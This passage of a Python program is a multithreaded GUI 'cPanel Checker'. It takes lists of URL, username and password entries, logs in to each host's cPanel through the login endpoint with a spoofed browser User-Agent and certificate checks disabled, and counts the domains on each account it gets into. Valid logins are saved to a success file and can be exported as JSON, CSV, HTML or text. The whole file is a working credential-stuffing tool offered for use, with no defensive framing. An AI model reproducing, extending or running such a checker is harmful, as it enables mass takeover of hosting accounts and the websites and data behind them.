                parts = line.strip().split('|')
                if len(parts) == 3 and all(parts):
                    valid_count += 1
            
            if valid_count == 0:
                messagebox.showerror("Error", "No valid credentials found in input file!")
                return
                
            self.total_credentials = valid_count
            
        except FileNotFoundError:
            messagebox.showerror("Error", f"Input file not found: {self.input_file}")
            return
        except Exception as e:
            messagebox.showerror("Error", f"Failed to read input file: {e}")
            return

        # Reset counters and caches
        self.processed_count = 0
        self.success_count = 0
        self.fail_count = 0
        self.results = []
        self.failed_results = []
        self.recent_activity.clear()
        self.scan_start_time = time.time()

        # Initialize performance caches
        self.session_cache = {}  # Cache HTTP sessions
        self.dns_cache = {}      # Cache DNS resolutions
        self._last_ui_update = 0
        self._ui_update_counter = 0
        self._ssl_warnings_disabled = False

        # Update UI
        self.is_running = True
        self.is_paused = False
        self.start_btn.configure(state="disabled", text="🔄 Scanning...")
        self.pause_btn.configure(state="normal")
        self.stop_btn.configure(state="normal")
        self.progress_bar.set(0)
        self.progress_label.configure(text="Initializing...")

        # Clear previous results
        for item in self.results_tree.get_children():
            self.results_tree.delete(item)
        self.log_text.delete("1.0", "end")
        self.activity_text.config(state="normal")
        self.activity_text.delete("1.0", "end")
        self.activity_text.config(state="disabled")

        # Initialize real-time chart
        self.initialize_chart()

        # Set output file if not specified
        if not self.output_file:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            self.output_file = f"{os.path.splitext(self.input_file)[0]}_success_{timestamp}.txt"
            self.output_file_label.configure(text=os.path.basename(self.output_file))

        # Start scanning thread
        self.checker_thread = threading.Thread(target=self.run_scanner, daemon=True)
        self.checker_thread.start()

        # Add detailed startup activity
        self.add_recent_activity(f"🚀 SCANNING STARTED: {self.total_credentials} credentials | {self.current_threads} threads | Timeout: {self.timeout_entry.get()}s", verbose=True)
        self.add_recent_activity(f"📁 Input: {os.path.basename(self.input_file)} | Output: {os.path.basename(self.output_file)}", verbose=True)
        self.add_recent_activity(f"⚙️ Configuration: Retries={self.retry_entry.get()} | Delay={self.retry_delay_entry.get()}s", verbose=True)

        self.log_message("🚀 Scanning started!", "header")
        self.status_label.configure(text="Scanning in progress...")

    def pause_scanning(self):
        """Pause or resume scanning"""
        if not self.is_running:
            return

        self.is_paused = not self.is_paused
        if self.is_paused:
            self.pause_btn.configure(text="▶️ Resume")
            self.log_message("⏸️ Scanning paused", "warning")
            self.status_label.configure(text="Scanning paused")
        else:
            self.pause_btn.configure(text="⏸️ Pause")
            self.log_message("▶️ Scanning resumed", "info")
            self.status_label.configure(text="Scanning in progress...")

    def stop_scanning(self):
        """Stop scanning"""
        if not self.is_running:
            return

        self.is_running = False
        self.is_paused = False

        # Reset chart to placeholder
        self.reset_chart()

        self.start_btn.configure(state="normal", text="🚀 Start Scanning")
        self.pause_btn.configure(state="disabled", text="⏸️ Pause")
        self.stop_btn.configure(state="disabled", text="⏹️ Stop")

        self.progress_label.configure(text="Stopped by user")
        self.add_recent_activity("⏹️ SCANNING STOPPED by user request", verbose=True)
        self.log_message("⏹️ Scanning stopped", "warning")
        self.status_label.configure(text="Ready")

    def run_scanner(self):
        """Run the scanner in a separate thread with sanitization"""
        try:
            # Read and parse input file
            with open(self.input_file, 'r', encoding="utf-8") as f:
                raw_lines = f.readlines()

            # Sanitize the list first
            sanitized_credentials, invalid_count, duplicates_removed = self.sanitize_list(raw_lines)
            
            if invalid_count > 0:
                self.log_message(f"Removed {invalid_count} invalid lines during sanitization", "warning")
            if duplicates_removed > 0:
                self.log_message(f"Removed {duplicates_removed} duplicate lines during sanitization", "info")

            if not sanitized_credentials:
                self.log_message("No valid credentials found after sanitization!", "error")
                return

            urls = sanitized_credentials
            total_count = len(urls)
            self.total_credentials = total_count
            
            self.log_message(f"Processing {total_count} sanitized credentials", "info")

            # Update progress
            self.progress_queue.put(("total", total_count))

            # Import and configure settings
            global REQUEST_TIMEOUT, MAX_RETRIES, RETRY_DELAY
            REQUEST_TIMEOUT = int(self.timeout_entry.get())
            MAX_RETRIES = int(self.retry_entry.get())
            RETRY_DELAY = float(self.retry_delay_entry.get())

            # Start checking with optimized thread pool
            from concurrent.futures import ThreadPoolExecutor, as_completed

            # Use configured threads for I/O bound operations
            with ThreadPoolExecutor(max_workers=self.current_threads, thread_name_prefix="cpanel-checker") as executor:
                futures = {}
                for url, username, password in urls:
                    if not self.is_running:
                        break
                    future = executor.submit(self.check_single_credential, url, username, password)
                    futures[future] = (url, username, password)

                for future in as_completed(futures):
                    if not self.is_running:
                        break

                    url, username, password = futures[future]
                    try:
                        result = future.result()
                        self.process_result(result, url, username, password)
                    except Exception as e:
                        self.log_message(f"Thread error for {url}: {e}", "error")

            # Scanning complete
            self.progress_queue.put(("complete", None))

            # Add completion activity
            success_rate = (self.success_count / self.total_credentials * 100) if self.total_credentials > 0 else 0
            scan_duration = time.time() - self.scan_start_time
            self.add_recent_activity(f"🎉 SCANNING COMPLETED: {self.success_count} successes, {self.fail_count} failures | Rate: {success_rate:.1f}%", verbose=True)
            self.add_recent_activity(f"⏱️ Duration: {scan_duration:.1f}s | 📊 Final Stats: {self.total_credentials} total | {self.success_count} valid | {self.fail_count} invalid", verbose=True)

            self.log_message("🎉 Scanning completed!", "success")

        except Exception as e:
            self.log_message(f"Scanner error: {e}", "error")
        finally:
            self.is_running = False

            # Cleanup performance caches
            try:
                if hasattr(self, 'session_cache'):
                    for session in self.session_cache.values():
                        try:
                            session.close()
                        except:
                            pass
                    self.session_cache.clear()
            except:
                pass

            # Reset UI on main thread
            self.root.after(0, self.reset_ui_after_scan)

    def check_single_credential(self, url, username, password):
        """Check a single credential using actual cPanel login logic"""
        result = {"status": "failed", "error": "Unknown error", "domains": 0}

        # Get configuration values
        timeout = int(self.timeout_entry.get())
        max_retries = int(self.retry_entry.get())
        retry_delay = float(self.retry_delay_entry.get())

        # Use cached session for better performance
        session_key = f"{url}_{username}"
        if not hasattr(self, 'session_cache'):
            self.session_cache = {}

        if session_key not in self.session_cache:
            import requests.adapters
            s = requests.Session()
            # Configure optimized connection pooling
            adapter = requests.adapters.HTTPAdapter(
                pool_connections=20,  # Increased for better reuse
                pool_maxsize=50,      # Allow more concurrent connections
                max_retries=0,        # We handle retries ourselves
                pool_block=False
            )
            s.mount('http://', adapter)
            s.mount('https://', adapter)

            # Optimize session settings for performance
            s.headers.update({
                'Connection': 'keep-alive',
                'Keep-Alive': 'timeout=30, max=1000'
            })

            # Disable SSL warnings once globally
            if not hasattr(self, '_ssl_warnings_disabled'):
                import urllib3
                urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
                self._ssl_warnings_disabled = True

            self.session_cache[session_key] = s
        else:
            s = self.session_cache[session_key]

        # Retry logic with optimized error handling
        for attempt in range(max_retries + 1):
            try:
                # Prepare login data
                data_user_pass = {
                    "user": username,
                    "pass": password
                }

                # Use optimized headers for better performance
                headers = {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
                    'Accept': 'application/json, text/plain, */*',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                }

                resp = s.post(f"{url}/login/?login_only=1", data=data_user_pass,
                             timeout=timeout, allow_redirects=False, verify=False, headers=headers)

                if resp.status_code != 200:
                    if attempt == max_retries:  # Only raise on final attempt
                        raise Exception(f"HTTP {resp.status_code}")
                    continue

                # Parse login response
                login_resp = json.loads(resp.text)

                if "security_token" not in login_resp:
                    if attempt == max_retries:
                        raise Exception("Invalid login response - no security token")
                    continue

                # Extract session token
                cpsess_token = login_resp["security_token"][7:]

                # Get domain information with optimized request (skip https redirect for speed)
                domain_headers = headers.copy()
                domain_headers['X-Requested-With'] = 'XMLHttpRequest'

                domain_resp = s.post(
                    f"{url}/cpsess{cpsess_token}/execute/DomainInfo/domains_data",
                    data={"return_https_redirect_status": "0"},  # Skip redirect check for speed
                    timeout=timeout, verify=False, headers=domain_headers
                )

                if domain_resp.status_code != 200:
                    if attempt == max_retries:
                        raise Exception(f"Domain data HTTP {domain_resp.status_code}")
                    continue

                domains_data = json.loads(domain_resp.text)

                # Count domains efficiently
                total_domains = 1  # Main domain
                if domains_data.get("status") == 1:
                    data = domains_data.get("data", {})
                    total_domains += len(data.get("sub_domains", []))
                    total_domains += len(data.get("addon_domains", []))

                # Success!
                result = {
                    "status": "success",
                    "domains": total_domains,
                    "error": ""
                }
                break  # Exit retry loop on success

            except requests.exceptions.Timeout:
                if attempt == max_retries:
                    result = {"status": "failed", "domains": 0, "error": f"Connection timeout after {max_retries + 1} attempts"}
            except requests.exceptions.ConnectionError as e:
                if attempt == max_retries:
                    result = {"status": "failed", "domains": 0, "error": f"Connection failed: {str(e)}"}
            except json.JSONDecodeError as e:
                if attempt == max_retries:
                    result = {"status": "failed", "domains": 0, "error": f"Invalid JSON response: {str(e)}"}
            except Exception as e:
                if attempt == max_retries:
                    result = {"status": "failed", "domains": 0, "error": f"Login failed: {str(e)}"}

            # Optimized delay between retries with exponential backoff
            if attempt < max_retries:
                time.sleep(min(retry_delay * (1.5 ** attempt), 5.0))  # Exponential backoff with cap

        return result

    def process_result(self, result, url, username, password):
        """Process a single result with live updates"""
        if result["status"] == "success":
            self.success_count += 1
            domains = result.get("domains", 1)
            self.results.append((url, username, password, "Success", domains, ""))

            self.log_message(f"[SUCCESS] {url} | User: {username} | Domains: {domains}", "success")
            self.add_recent_activity(f"✅ SUCCESS: {url[:35]}... | {username} | {domains} domains found", verbose=True)

            # Save to output file
            try:
                with open(self.output_file, "a", encoding="utf-8") as f:
                    f.write(f"{url}|{username}|{password}\n")
            except Exception as e:
                self.log_message(f"Failed to save result: {e}", "error")

        else:
            self.fail_count += 1
            error = result.get("error", "Unknown error")
            self.failed_results.append((url, username, password, "Failed", 0, error))

            self.log_message(f"[FAILED] {url} | User: {username} | Error: {error}", "error")
            # Truncate error message for activity feed
            short_error = error.split(' (attempt')[0] if ' (attempt' in error else error[:35]
            self.add_recent_activity(f"❌ FAILED: {url[:35]}... | {username} | {short_error}", verbose=True)

        self.processed_count += 1

        # Batch UI updates for better performance - update every 5 credentials or 100ms
        current_time = time.time()
        if not hasattr(self, '_last_ui_update'):
            self._last_ui_update = 0
        if not hasattr(self, '_ui_update_counter'):
            self._ui_update_counter = 0

        self._ui_update_counter += 1
        should_update = (self._ui_update_counter >= 5) or (current_time - self._last_ui_update >= 0.1)

        if should_update:
            # Update stats on main thread
            self.root.after(0, lambda: self.update_live_stats(self.processed_count, self.success_count, self.fail_count))
            # Update chart data
            self.root.after(0, lambda: self.update_chart_data())

            self._last_ui_update = current_time
            self._ui_update_counter = 0

        # Add periodic progress updates to activity feed - less frequent
        if self.processed_count % 50 == 0 and self.processed_count > 0:  # Every 50 credentials
            progress_pct = (self.processed_count / self.total_credentials * 100) if self.total_credentials > 0 else 0
            elapsed = time.time() - self.scan_start_time
            rate = self.processed_count / elapsed if elapsed > 0 else 0

            # Calculate estimated time remaining
            remaining = self.total_credentials - self.processed_count
            eta_seconds = remaining / rate if rate > 0 else 0
            eta_str = f" | ETA: {eta_seconds:.0f}s" if eta_seconds < 300 else f" | ETA: {eta_seconds/60:.1f}m"

            self.add_recent_activity(f"📈 Progress: {self.processed_count}/{self.total_credentials} ({progress_pct:.1f}%) | Rate: {rate:.1f} cred/sec{eta_str}", verbose=True)

        # Always queue stats for backup (but don't update UI immediately)
        self.stats_queue.put(("update", self.processed_count, self.success_count, self.fail_count))

    def reset_ui_after_scan(self):
        """Reset UI after scan completion"""
        self.start_btn.configure(state="normal", text="🚀 Start Scanning")
        self.pause_btn.configure(state="disabled", text="⏸️ Pause")
        self.stop_btn.configure(state="disabled", text="⏹️ Stop")

    def log_message(self, message, level="info"):
        """Add a message to the log"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        full_message = f"[{timestamp}] {message}\n"

        self.log_queue.put((full_message, level))

    def add_recent_activity(self, activity, verbose=True):
        """Add to recent activity feed with timestamp and more details"""
        timestamp = datetime.now().strftime("%H:%M:%S")

        if verbose:
            # Make activity more verbose with status indicators and timing
            activity = f"[{timestamp}] {activity}"

        self.recent_activity.append(activity)
        # Update activity display immediately
        self.root.after(0, self.update_activity_display)

    def update_activity_display(self):
        """Update the activity display with auto-scroll and performance optimizations"""
        try:
            self.activity_text.config(state="normal")
            self.activity_text.delete("1.0", "end")

            # Display last 50 activities for performance (deque is already limited to 50)
            for activity in reversed(list(self.recent_activity)):
                self.activity_text.insert("end", f"{activity}\n")

            self.activity_text.config(state="disabled")

            # Ensure auto-scroll works properly - multiple attempts for reliability
            self.activity_text.after(10, lambda: self.activity_text.see("end"))
            self.activity_text.after(50, lambda: self.activity_text.see("end"))
            self.activity_text.after(100, lambda: self.activity_text.see("end"))

        except Exception as e:
            print(f"Error updating activity display: {e}")

    def update_live_stats(self, processed, success, failed):
        """Update statistics cards immediately"""
        try:
            # Update progress bar
            if self.total_credentials > 0:
                progress = processed / self.total_credentials
                self.progress_bar.set(progress)
                self.progress_label.configure(text=f"Processed {processed}/{self.total_credentials}")

            # Update stat cards
            success_rate = f"{(success/(processed) if processed > 0 else 0)*100:.1f}%"

            self.successful_card.configure(text=str(success))
            self.failed_card.configure(text=str(failed))
            self.processed_card.configure(text=str(processed))
            self.success_rate_card.configure(text=success_rate)

            # Update results tree if we have new results
            if self.results or self.failed_results:
                self.root.after(0, self.update_results_tree)

        except Exception as e:
            print(f"Error updating live stats: {e}")

    def update_chart_data(self):
        """Update the real-time chart with current data"""
        try:
            if not hasattr(self, 'chart_canvas') or not self.is_running:
                return

            # Update chart data
            self.chart_data['processed'].append(self.processed_count)
            self.chart_data['successful'].append(self.success_count)
            self.chart_data['failed'].append(self.fail_count)

            # Keep only last 50 data points for performance
            for key in self.chart_data:
                if len(self.chart_data[key]) > 50:
                    self.chart_data[key].pop(0)

            # Update the plot
            self.ax.clear()
            x_data = list(range(len(self.chart_data['processed'])))

            self.ax.plot(x_data, self.chart_data['processed'], 'b-', label='Processed', linewidth=2)
            self.ax.plot(x_data, self.chart_data['successful'], 'g-', label='Successful', linewidth=2)
            self.ax.plot(x_data, self.chart_data['failed'], 'r-', label='Failed', linewidth=2)

            self.ax.set_title('Live Scanning Progress', fontsize=12, fontweight='bold')
            self.ax.set_xlabel('Time (updates)', fontsize=10)
            self.ax.set_ylabel('Count', fontsize=10)
            self.ax.legend(loc='upper left', fontsize=8)
            self.ax.grid(True, alpha=0.3)

            # Refresh the canvas
            self.chart_canvas.draw()

        except Exception as e:
            print(f"Error updating chart: {e}")

    def initialize_chart(self):
        """Initialize the real-time matplotlib chart"""
        try:
            # Remove placeholder label
            self.chart_label.pack_forget()

            # Create matplotlib figure
            self.fig, self.ax = plt.subplots(figsize=(6, 4), dpi=100)
            self.fig.patch.set_facecolor('#2b2b2b')
            self.ax.set_facecolor('#2b2b2b')

            # Style the chart for dark theme
            self.ax.tick_params(colors='white')
            self.ax.xaxis.label.set_color('white')
            self.ax.yaxis.label.set_color('white')
            self.ax.title.set_color('white')

            # Create canvas
            self.chart_canvas = FigureCanvasTkAgg(self.fig, master=self.chart_frame)
            self.chart_canvas.get_tk_widget().pack(fill="both", expand=True)

            # Reset chart data
            self.chart_data = {
                'processed': [0],
                'successful': [0],
                'failed': [0]
            }

            # Initial plot
            self.update_chart_data()

        except Exception as e:
            print(f"Error initializing chart: {e}")
            # Fallback to label if chart fails
            if hasattr(self, 'chart_label'):
                self.chart_label.pack(expand=True)

    def reset_chart(self):
        """Reset chart to placeholder state"""
        try:
            if hasattr(self, 'chart_canvas'):
                self.chart_canvas.get_tk_widget().pack_forget()
                delattr(self, 'chart_canvas')
                delattr(self, 'fig')
                delattr(self, 'ax')

            # Show placeholder label
            if not hasattr(self, 'chart_label'):
                self.chart_label = ctk.CTkLabel(self.chart_frame, text="Chart will appear here during scanning...")
            self.chart_label.pack(expand=True)

        except Exception as e:
            print(f"Error resetting chart: {e}")

    def start_log_monitor(self):
        """Start monitoring the log queue"""
        self.log_thread = threading.Thread(target=self.monitor_logs, daemon=True)
        self.log_thread.start()

        # Also monitor stats and progress queues
        self.root.after(100, self.monitor_queues)

    def monitor_logs(self):
        """Monitor the log queue and update display"""
        while True:
            try:
                message, level = self.log_queue.get(timeout=1)
                self.root.after(0, lambda m=message, l=level: self.display_log_message(m, l))
            except queue.Empty:
                continue

    def display_log_message(self, message, level):
        """Display a log message in the GUI"""
        # Apply current filter
        current_filter = self.log_level_combo.get()
        if current_filter != "All" and current_filter.lower() != level:
            return

        self.log_text.insert("end", message, level)

        if self.auto_scroll_var.get():
            self.log_text.see("end")

    def monitor_queues(self):
        """Monitor progress and stats queues with higher frequency"""
        try:
            updated = False

            # Check progress queue
            try:
                msg_type, data = self.progress_queue.get_nowait()
                if msg_type == "total":
                    self.progress_label.configure(text=f"Processing {data} credentials...")
                    updated = True
                elif msg_type == "complete":
                    self.progress_bar.set(1.0)
                    self.progress_label.configure(text="Scan completed!")
                    # Reset chart to final state
                    self.root.after(0, self.update_chart_data)
                    updated = True
            except queue.Empty:
                pass

            # Check stats queue - process all available updates
            while True:
                try:
                    msg_type, processed, success, failed = self.stats_queue.get_nowait()
                    if msg_type == "update":
                        # Update progress bar
                        if self.total_credentials > 0:
                            progress = processed / self.total_credentials
                            self.progress_bar.set(progress)
                            self.progress_label.configure(text=f"Processed {processed}/{self.total_credentials}")

                        # Update stat cards
                        success_rate = f"{(success/(processed) if processed > 0 else 0)*100:.1f}%"

                        self.successful_card.configure(text=str(success))
                        self.failed_card.configure(text=str(failed))
                        self.processed_card.configure(text=str(processed))
                        self.success_rate_card.configure(text=success_rate)

                        # Update results tree periodically (not on every update for performance)
                        if processed % 10 == 0:  # Update every 10 results
                            self.root.after(0, self.update_results_tree)

                        updated = True

                except queue.Empty:
                    break

            # Force UI update if we made changes
            if updated and self.is_running:
                self.root.update_idletasks()

        except Exception as e:
            print(f"Error in monitor_queues: {e}")

        finally:
            # Schedule next check - more frequent updates
            if self.is_running:
                self.root.after(50, self.monitor_queues)  # 50ms instead of 100ms

    def update_results_tree(self):
        """Update the results tree with current data"""
        # Clear existing items
        for item in self.results_tree.get_children():
            self.results_tree.delete(item)

        # Get filter type
        filter_type = self.filter_combo.get()
        
        # Add current results based on filter
        all_results = self.results + self.failed_results
        counter = 1
        for url, username, password, status, domains, error in all_results:
            # Apply filter
            if filter_type == "Successful" and status != "Success":
                continue
            elif filter_type == "Failed" and status != "Failed":
                continue
            # "All" shows everything
            
            self.results_tree.insert("", "end", values=(counter, url, username, password, status, domains, error))
            counter += 1

    def filter_results(self, filter_type):
        """Filter results display"""
        self.update_results_tree()  # Re-populate with current filter

    def search_results(self, event=None):
        """Search results"""
        search_term = self.search_entry.get().lower()
        if not search_term:
            self.update_results_tree()
            return

        # Clear and re-populate with search results
        for item in self.results_tree.get_children():
            self.results_tree.delete(item)

        all_results = self.results + self.failed_results
        for i, (url, username, password, status, domains, error) in enumerate(all_results, 1):
            if (search_term in url.lower() or
                search_term in username.lower() or
                search_term in status.lower()):
                self.results_tree.insert("", "end", values=(i, url, username, password, status, domains, error))

    def clear_filters(self):
        """Clear all filters"""
        self.filter_combo.set("All")
        self.search_entry.delete(0, "end")
        self.update_results_tree()

    def sort_results(self, col):
        """Sort results by column"""
        try:
            # Get all current items
            items = []
            for item in self.results_tree.get_children():
                values = self.results_tree.item(item, 'values')
                items.append((values, item))

            if not items:
                return

            # Determine sort key based on column
            col_index = {"#": 0, "URL": 1, "Username": 2, "Password": 3, "Status": 4, "Domains": 5, "Error": 6}.get(col, 0)

            # Sort items
            reverse = getattr(self, '_sort_reverse', {}).get(col, False)
            items.sort(key=lambda x: x[0][col_index] if col_index < len(x[0]) else "", reverse=reverse)

            # Toggle sort direction for next click
            if not hasattr(self, '_sort_reverse'):
                self._sort_reverse = {}
            self._sort_reverse[col] = not reverse

            # Reinsert items in sorted order
            for i, (values, item) in enumerate(items):
                self.results_tree.move(item, '', i)

        except Exception as e:
            self.log_message(f"Error sorting results: {e}", "warning")

    def clear_logs(self):
        """Clear the log display"""
        self.log_text.delete("1.0", "end")

    def filter_logs(self, level):
        """Filter logs by level"""
        # Re-display all logs with new filter
        self.clear_logs()
        # In a real implementation, you'd re-process the log history

    def export_results(self):
        """Export results in selected format"""
        if not self.results and not self.failed_results:
            messagebox.showwarning("Warning", "No results to export!")
            return

        format_type = self.export_format.get()
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S") if self.export_with_timestamp.get() else ""

        base_name = f"cpanel_results_{timestamp}" if timestamp else "cpanel_results"
        extension = {"json": ".json", "csv": ".csv", "html": ".html", "txt": ".txt"}[format_type]

        file_path = filedialog.asksaveasfilename(
            title="Export Results",
            defaultextension=extension,
            filetypes=[(f"{format_type.upper()} files", f"*{extension}"), ("All files", "*.*")],
            initialfile=base_name
        )

        if not file_path:
            return

        try:
            results_to_export = self.results if self.export_success_only.get() else (self.results + self.failed_results)

            if format_type == "json":
                self.export_json(file_path, results_to_export)
            elif format_type == "csv":
                self.export_csv(file_path, results_to_export)
            elif format_type == "html":
                self.export_html(file_path, results_to_export)
            elif format_type == "txt":
                self.export_txt(file_path, results_to_export)

            # Update export history
            export_time = datetime.now().strftime("%H:%M:%S")
            history_msg = f"[{export_time}] Exported {len(results_to_export)} results to {os.path.basename(file_path)} ({format_type.upper()})\n"
            self.export_history_text.config(state="normal")
            self.export_history_text.insert("end", history_msg)
            self.export_history_text.config(state="disabled")
            self.export_history_text.see("end")

            messagebox.showinfo("Success", f"Results exported to {file_path}")

        except Exception as e:
            messagebox.showerror("Export Error", f"Failed to export results: {e}")

    def export_json(self, file_path, results):
        """Export results as JSON"""
        data = {
            "export_time": datetime.now().isoformat(),
            "total_results": len(results),
            "successful": len([r for r in results if r[3] == "Success"]),
            "failed": len([r for r in results if r[3] == "Failed"]),
            "results": [
                {
                    "url": r[0],
                    "username": r[1],
                    "password": r[2],
                    "status": r[3],
                    "domains": r[4],
                    "error": r[5] if len(r) > 5 else ""
                } for r in results
            ]
        }
        with open(file_path, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=2, ensure_ascii=False)

    def export_csv(self, file_path, results):
        """Export results as CSV"""
        with open(file_path, 'w', newline='', encoding='utf-8') as f:
            writer = csv.writer(f)
            writer.writerow(["URL", "Username", "Password", "Status", "Domains", "Error"])
            for result in results:
                writer.writerow(result)

    def export_html(self, file_path, results):
        """Export results as HTML report"""
        html_content = f"""
        <!DOCTYPE html>
        <html>
        <head>
            <title>cPanel Checker Results</title>
            <style>
                body {{ font-family: Arial, sans-serif; margin: 20px; }}
                .header {{ background: #007bff; color: white; padding: 20px; border-radius: 5px; }}
                .stats {{ display: flex; gap: 20px; margin: 20px 0; }}
                .stat-card {{ background: #f8f9fa; padding: 15px; border-radius: 5px; flex: 1; }}
                table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
                th, td {{ padding: 10px; text-align: left; border-bottom: 1px solid #ddd; }}
                th {{ background-color: #f8f9fa; }}
                .success {{ color: #28a745; }}
                .failed {{ color: #dc3545; }}
            </style>
        </head>
        <body>
            <div class="header">
                <h1>cPanel Checker Results</h1>
                <p>Generated on {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
            </div>

            <div class="stats">
                <div class="stat-card">
                    <h3>Total Results</h3>
                    <p>{len(results)}</p>
                </div>
                <div class="stat-card">
                    <h3>Successful</h3>
                    <p class="success">{len([r for r in results if r[3] == 'Success'])}</p>
                </div>
                <div class="stat-card">
                    <h3>Failed</h3>
                    <p class="failed">{len([r for r in results if r[3] == 'Failed'])}</p>
                </div>
            </div>

            <table>
                <thead>
                    <tr>
                        <th>URL</th>
                        <th>Username</th>
                        <th>Password</th>
                        <th>Status</th>
                        <th>Domains</th>
                        <th>Error</th>
                    </tr>
                </thead>
                <tbody>
        """

        for result in results:
            status_class = "success" if result[3] == "Success" else "failed"
            # Escape user-controlled data to prevent XSS
            url_escaped = html.escape(str(result[0])) if result[0] else ""
            username_escaped = html.escape(str(result[1])) if result[1] else ""
            password_escaped = html.escape(str(result[2])) if result[2] else ""
            domains_escaped = html.escape(str(result[4])) if result[4] else ""
            error_escaped = html.escape(str(result[5])) if len(result) > 5 and result[5] else ""
            
            html_content += f"""
                    <tr>
                        <td>{url_escaped}</td>
                        <td>{username_escaped}</td>
                        <td>{password_escaped}</td>
                        <td class="{status_class}">{result[3]}</td>
                        <td>{domains_escaped}</td>
                        <td>{error_escaped}</td>
                    </tr>
            """

        html_content += """
                </tbody>
            </table>
        </body>
        </html>
        """

        with open(file_path, 'w', encoding='utf-8') as f:
            f.write(html_content)

    def export_txt(self, file_path, results):
        """Export results as text summary"""
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write("cPanel Checker Results\n")
            f.write("=" * 50 + "\n")
            f.write(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Total Results: {len(results)}\n")
            f.write(f"Successful: {len([r for r in results if r[3] == 'Success'])}\n")
            f.write(f"Failed: {len([r for r in results if r[3] == 'Failed'])}\n")
            f.write("\nDetailed Results:\n")
            f.write("-" * 50 + "\n")

            for result in results:
                status_icon = "✓" if result[3] == "Success" else "✗"
                f.write(f"{status_icon} {result[0]} | {result[1]} | {result[2]} | {result[3]}")
                if result[4] > 0:
                    f.write(f" | Domains: {result[4]}")
                if len(result) > 5 and result[5]:
                    f.write(f" | Error: {result[5]}")
                f.write("\n")


    def update_status_time(self):
        """Update the status bar time"""
        current_time = datetime.now().strftime("%H:%M:%S")
        self.status_time_label.configure(text=current_time)
        self.root.after(1000, self.update_status_time)

    def run(self):
        """Start the GUI"""
        self.root.mainloop()

if __name__ == "__main__":
    app = CPanelCheckerGUI()
    app.run()
